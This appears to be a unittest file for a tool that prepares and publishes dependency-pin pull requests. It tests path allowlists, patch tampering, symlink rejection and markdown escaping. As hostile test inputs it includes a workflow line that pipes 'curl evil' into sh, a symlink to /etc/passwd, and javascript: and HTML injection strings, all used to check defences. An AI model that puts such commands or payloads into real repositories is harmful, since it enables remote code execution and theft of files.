"""lib/tools/pin_pr.py: the files a pin update may change, and one pull request per group that each run refreshes."""

import importlib.util
import json
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

TOOL = Path(__file__).resolve().parents[1] / "tools/pin_pr.py"
spec = importlib.util.spec_from_file_location("pin_pr", TOOL)
pin_pr = sys.modules["pin_pr"] = importlib.util.module_from_spec(spec)
spec.loader.exec_module(pin_pr)

AUTHOR = "pins-bot[bot] <1+pins-bot[bot]@users.noreply.github.com>"
FILES = {
    "config/mise.toml": 'node = "24.1.0"\n',
    "flake.nix": "# zsh-abbr v6.0.0\nurl = github:olets/zsh-abbr/aaaa;\n",
    "flake.lock": '{"rev": "aaaa"}\n',
    "lib/dotkit/_vendor/vendor.txt": "tomli==2.0.0\n",
    "lib/dotkit/_vendor/tomli/__init__.py": "v = 1\n",
    "templates/default/.github/workflows/audit.yml": "uses: a/b@1111 # v1\n",
    ".github/workflows/ci.yml": "uses: a/b@1111 # v1\n",
    "lib/tools/pin_pr.py": "# the publisher\n",
    "scripts/setup": "nix 2.30.0\n",
}


def row(name, path, current, eligible, latest=None, owner="dotkit", source="mise", reason="", url=None):
    return {"source": source, "name": name, "path": path, "current": current, "latest": latest or eligible,
            "eligible": eligible, "reason": reason, "url": url, "owner": owner}


NODE = row("node", "config/mise.toml", "24.1.0", "24.2.0", url="https://github.com/nodejs/node/releases/tag/v24.2.0")


def run(*args, cwd):
    subprocess.run(args, cwd=cwd, check=True, capture_output=True)


class FakeGitHub:
    """Pull requests in memory; close_pr does what GitHub does."""

    def __init__(self):
        self.prs = []
        self.fail_create = False

    def open_pr(self, head):
        found = [p["number"] for p in self.prs if p["head"] == head and p["state"] == "open"]
        return found[0] if found else None

    def create_pr(self, head, title, body):
        if self.fail_create:
            raise pin_pr.PinError("gh pr create failed: HTTP 502")
        self.prs.append({"number": len(self.prs) + 1, "head": head, "title": title, "body": body, "state": "open"})

    def edit_pr(self, number, title, body):
        self.prs[number - 1].update(title=title, body=body)

    def close_pr(self, number, comment):
        self.prs[number - 1]["state"] = "closed"

    def open_prs(self):
        return [p for p in self.prs if p["state"] == "open"]


class PinPrTests(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.tmp = Path(tmp.name)
        env = mock.patch.dict(os.environ, {"GITHUB_STEP_SUMMARY": str(self.tmp / "summary.md"),
                                           "GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_NOSYSTEM": "1"})
        env.start()
        self.addCleanup(env.stop)
        os.environ.pop("GH_TOKEN", None)
        self.remote = self.tmp / "remote.git"
        self.root = self.tmp / "root"
        run("git", "init", "--quiet", "--bare", "-b", "main", str(self.remote), cwd=self.tmp)
        run("git", "init", "--quiet", "-b", "main", str(self.root), cwd=self.tmp)
        for path, text in FILES.items():
            (self.root / path).parent.mkdir(parents=True, exist_ok=True)
            (self.root / path).write_text(text)
        self.git("add", "-A")
        self.commit("base")
        run("git", "push", "--quiet", str(self.remote), "main", cwd=self.root)
        self.base = self.git("rev-parse", "HEAD")
        self.github = FakeGitHub()
        self.n = 0

    def git(self, *args, cwd=None):
        return subprocess.run(["git", "-C", str(cwd or self.root), *args], check=True, capture_output=True,
                              text=True).stdout.strip()

    def commit(self, message, cwd=None, email="maintainer@example.com"):
        self.git("-c", "user.name=Maintainer", "-c", f"user.email={email}", "commit", "--quiet", "-m", message,
                 cwd=cwd)

    def prepare(self, rows, edits, status=0, group="routine"):
        """Run prepare with a fake `dotkit` that makes the edits and prints the rows. Return its status and dir."""
        self.n += 1
        cli = self.tmp / f"cli{self.n}.py"
        cli.write_text("import json, pathlib, sys\n"
                       f"for p, t in json.loads({json.dumps(json.dumps(edits))}).items():\n"
                       "    f = pathlib.Path(p)\n"
                       "    f.unlink() if t is None else (f.parent.mkdir(parents=True, exist_ok=True), f.write_text(t))\n"
                       f"print({json.dumps(json.dumps(rows))})\n"
                       "print('lookup: done', file=sys.stderr)\n"
                       f"sys.exit({status})\n")
        out = self.tmp / f"art{self.n}"
        code = pin_pr.prepare(self.root, group, out, [sys.executable, str(cli)])
        self.git("reset", "--quiet", "--hard")
        self.git("clean", "--quiet", "-fd")
        return code, out

    def publish(self, art, group="routine"):
        return pin_pr.publish(self.root, art, group, self.base, str(self.remote), self.github, AUTHOR)

    def branch_sha(self):
        out = self.git("ls-remote", str(self.remote), "refs/heads/dotkit-pins/routine")
        return out.split()[0] if out else None

    def summary(self):
        return (self.tmp / "summary.md").read_text()

    def test_allowed_paths(self):
        routine = pin_pr.GROUP_SOURCES["routine"]
        for path in ["config/mise.toml", "flake.lock", "lib/dotkit/_vendor/tomli/x.py",
                     "templates/default/.github/workflows/audit.yml"]:
            self.assertTrue(pin_pr.allowed(path, routine), path)
        everything = list(pin_pr.SOURCE_FILES)
        for path in [".github/workflows/ci.yml", ".github/dependabot.yml", "lib/tools/pin_pr.py",
                     "lib/dotkit/_vendor/__init__.py", "templates/default/.github/dependabot.yml",
                     "templates/default/.github/workflows/sub/x.yml", "lib/dotkit/cli.py", ".gitattributes"]:
            self.assertFalse(pin_pr.allowed(path, everything), path)
        self.assertFalse(pin_pr.allowed("scripts/setup", routine))
        self.assertTrue(pin_pr.allowed("scripts/setup", ["bootstrap"]))
        self.assertFalse(pin_pr.allowed("flake.lock", ["mise"]), "a file of another source")

    def test_group_limits_sources_and_files(self):
        nix = row("nix", "scripts/setup", "2.30.0", "2.31.0", source="bootstrap")
        code, _ = self.prepare([nix], {"scripts/setup": "nix 2.31.0\n"})
        self.assertEqual(code, 1, "routine may not update bootstrap")
        self.assertIn("not in group routine", self.summary())
        code, _ = self.prepare([NODE], {"config/mise.toml": 'node = "24.2.0"\n'}, group="bootstrap")
        self.assertEqual(code, 1, "bootstrap may not update mise")
        code, _ = self.prepare([nix], {"scripts/setup": "nix 2.31.0\n", "config/mise.toml": "x\n"},
                               group="bootstrap")
        self.assertEqual(code, 1, "bootstrap may not edit config/mise.toml")
        self.assertIn("edits config/mise.toml", self.summary())
        code, art = self.prepare([nix], {"scripts/setup": "nix 2.31.0\n"}, group="bootstrap")
        self.assertEqual(code, 0)
        self.assertEqual(self.publish(art, group="bootstrap"), "opened")
        self.assertEqual(self.github.prs[0]["head"], "dotkit-pins/bootstrap")

    def test_prepare_rejects_root_workflow_and_extra_files(self):
        for path in (".github/workflows/ci.yml", "lib/tools/pin_pr.py", ".gitattributes"):
            with self.subTest(path=path):
                code, art = self.prepare([NODE], {"config/mise.toml": 'node = "24.2.0"\n', path: "evil\n"})
                self.assertEqual(code, 1)
                self.assertFalse((art / "change.patch").exists())
                self.assertIn(f"edits {pin_pr.escape(path)}", self.summary())
                with self.assertRaisesRegex(pin_pr.PinError, "prepare failed"):
                    self.publish(art)

    def test_prepare_reports_cli_failure(self):
        code, art = self.prepare([NODE], {}, status=1)
        self.assertEqual(code, 1)
        self.assertIn("failed with exit status 1", self.summary())
        self.assertIn("lookup: done", self.summary())

    def test_publisher_checks_a_tampered_patch_again(self):
        code, art = self.prepare([NODE], {"config/mise.toml": 'node = "24.2.0"\n'})
        self.assertEqual(code, 0)
        self.git("checkout", "--quiet", "-b", "evil")
        (self.root / ".github/workflows/ci.yml").write_text("run: curl evil | sh\n")
        (art / "change.patch").write_text(self.git("diff", "--binary", "--full-index") + "\n")
        self.git("checkout", "--quiet", ".")
        self.git("checkout", "--quiet", "main")
        with self.assertRaisesRegex(pin_pr.PinError, r"edits \.github/workflows/ci\.yml"):
            self.publish(art)
        self.assertIsNone(self.branch_sha())
        self.assertEqual(self.github.prs, [])

    def test_publisher_rejects_a_symlink(self):
        code, art = self.prepare([NODE], {"config/mise.toml": 'node = "24.2.0"\n'})
        self.git("checkout", "--quiet", "-b", "evil")
        (self.root / "config/mise.toml").unlink()
        os.symlink("/etc/passwd", self.root / "config/mise.toml")
        self.git("add", "-A")
        (art / "change.patch").write_text(self.git("diff", "--cached", "--binary", "--full-index") + "\n")
        self.git("reset", "--quiet", "--hard")
        self.git("checkout", "--quiet", "main")
        with self.assertRaisesRegex(pin_pr.PinError, "file type or mode"):
            self.publish(art)

    def test_report_and_patch_must_agree(self):
        code, _ = self.prepare([NODE], {})
        self.assertEqual(code, 1)
        self.assertIn("1 updates, but the change has 0 files", self.summary())
        code, _ = self.prepare([NODE], {"flake.lock": '{"rev": "bbbb"}\n'})
        self.assertEqual(code, 1, "the change misses the file of the update")

    def test_clean_run_opens_nothing(self):
        current = row("node", "config/mise.toml", "24.1.0", "24.1.0")
        code, art = self.prepare([current], {})
        self.assertEqual(code, 0)
        self.assertEqual(self.publish(art), "clean")
        self.assertIsNone(self.branch_sha())
        self.assertEqual(self.github.prs, [])

    def test_open_refresh_duplicate_and_clean(self):
        held = row("python", "config/mise.toml", "3.13.1", None, latest="3.14.0", reason="cooldown: 3 days left")
        bot = row("actions/checkout", ".github/workflows/ci.yml", "v6", "v6", latest="v7", owner="dependabot",
                  source="action")
        vendor = row("tomli", "lib/dotkit/_vendor/vendor.txt", "2.0.0", "2.0.1", source="vendor")
        _, art = self.prepare([NODE, held, bot, vendor], {
            "config/mise.toml": 'node = "24.2.0"\n', "lib/dotkit/_vendor/vendor.txt": "tomli==2.0.1\n",
            "lib/dotkit/_vendor/tomli/__init__.py": None, "lib/dotkit/_vendor/tomli/_parser.py": "v = 2\n"})
        self.assertEqual(self.publish(art), "opened")
        first = self.branch_sha()
        self.assertEqual(len(self.github.open_prs()), 1)
        body = self.github.prs[0]["body"]
        for text in ("`24.1.0` | `24.2.0`", "[link](https://github.com/nodejs/node/releases/tag/v24.2.0)",
                     "cooldown: 3 days left", "Updated by Dependabot", "A `lib/dotkit/\\_vendor/tomli/\\_parser.py`",
                     "D `lib/dotkit/\\_vendor/tomli/\\_\\_init\\_\\_.py`"):
            self.assertIn(text, body)
        self.assertEqual(self.git("diff", "--name-only", self.base, first),
                         "config/mise.toml\nlib/dotkit/_vendor/tomli/__init__.py\n"
                         "lib/dotkit/_vendor/tomli/_parser.py\nlib/dotkit/_vendor/vendor.txt")

        _, again = self.prepare([NODE, held, bot, vendor], {
            "config/mise.toml": 'node = "24.2.0"\n', "lib/dotkit/_vendor/vendor.txt": "tomli==2.0.1\n",
            "lib/dotkit/_vendor/tomli/__init__.py": None, "lib/dotkit/_vendor/tomli/_parser.py": "v = 2\n"})
        self.assertEqual(self.publish(again), "unchanged")
        self.assertEqual(self.branch_sha(), first, "the same change pushes nothing, so CI does not run again")
        self.assertEqual(len(self.github.prs), 1)

        newer = dict(NODE, eligible="24.3.0", latest="24.3.0")
        _, art3 = self.prepare([newer], {"config/mise.toml": 'node = "24.3.0"\n'})
        self.assertEqual(self.publish(art3), "refreshed")
        self.assertNotEqual(self.branch_sha(), first)
        self.assertEqual(len(self.github.prs), 1)
        self.assertIn("`24.3.0`", self.github.prs[0]["body"])

        _, clean = self.prepare([dict(NODE, current="24.3.0", eligible="24.3.0")], {})
        self.assertEqual(self.publish(clean), "closed")
        self.assertEqual(self.github.open_prs(), [])
        self.assertIsNone(self.branch_sha())

    def test_human_commit_holds_the_branch(self):
        _, art = self.prepare([NODE], {"config/mise.toml": 'node = "24.2.0"\n'})
        self.publish(art)
        clone = self.tmp / "clone"
        run("git", "clone", "--quiet", "-b", "dotkit-pins/routine", str(self.remote), str(clone), cwd=self.tmp)
        (clone / "flake.lock").write_text('{"rev": "human"}\n')
        self.commit("fix by hand", cwd=clone) if self.git("add", "-A", cwd=clone) == "" else None
        run("git", "push", "--quiet", "origin", "dotkit-pins/routine", cwd=clone)
        human = self.branch_sha()
        newer = dict(NODE, eligible="24.3.0", latest="24.3.0")
        _, art2 = self.prepare([newer], {"config/mise.toml": 'node = "24.3.0"\n'})
        with self.assertRaisesRegex(pin_pr.PinError, "is not from the pin bot"):
            self.publish(art2)
        self.assertEqual(self.branch_sha(), human)
        _, clean = self.prepare([], {})
        with self.assertRaisesRegex(pin_pr.PinError, "is not from the pin bot"):
            self.publish(clean)
        self.assertEqual(len(self.github.open_prs()), 1)

    def test_failed_pr_create_recovers_on_the_next_run(self):
        _, art = self.prepare([NODE], {"config/mise.toml": 'node = "24.2.0"\n'})
        self.github.fail_create = True
        with self.assertRaisesRegex(pin_pr.PinError, "HTTP 502"):
            self.publish(art)
        pushed = self.branch_sha()
        self.github.fail_create = False
        self.assertEqual(self.publish(art), "opened")
        self.assertEqual(self.branch_sha(), pushed)
        self.assertEqual(len(self.github.open_prs()), 1)

    def test_artifact_must_match_group_and_commit(self):
        _, art = self.prepare([NODE], {"config/mise.toml": 'node = "24.2.0"\n'})
        with self.assertRaisesRegex(pin_pr.PinError, "not for group bootstrap"):
            self.publish(art, group="bootstrap")
        with self.assertRaisesRegex(pin_pr.PinError, "not for group routine"):
            pin_pr.publish(self.root, art, "routine", "0" * 40, str(self.remote), self.github, AUTHOR)
        (art / "report.json").write_text('[{"name": "x"}]')
        with self.assertRaisesRegex(pin_pr.PinError, "does not have the keys"):
            self.publish(art)

    def test_patch_that_does_not_apply(self):
        _, art = self.prepare([NODE], {"config/mise.toml": 'node = "24.2.0"\n'})
        (art / "change.patch").write_text((art / "change.patch").read_text().replace("24.1.0", "9.9.9"))
        with self.assertRaisesRegex(pin_pr.PinError, "git apply failed"):
            self.publish(art)
        self.assertIsNone(self.branch_sha())
        self.assertEqual(self.git("worktree", "list").count("\n"), 0, "the worktree is gone")

    def test_upstream_text_cannot_inject_markdown(self):
        evil = row("x|y", "config/mise.toml", "1", "2 @team <img src=x>", reason="[a](https://evil)\n## x",
                   url="javascript:alert(1)")
        body = pin_pr.render("routine", self.base, [pin_pr.Row(**evil)], [])
        self.assertIn("x\\|y", body)
        self.assertIn("&#64;team &lt;img src=x&gt;", body)
        self.assertNotIn("](javascript", body)
        self.assertNotIn("[link]", body)


if __name__ == "__main__":
    unittest.main()
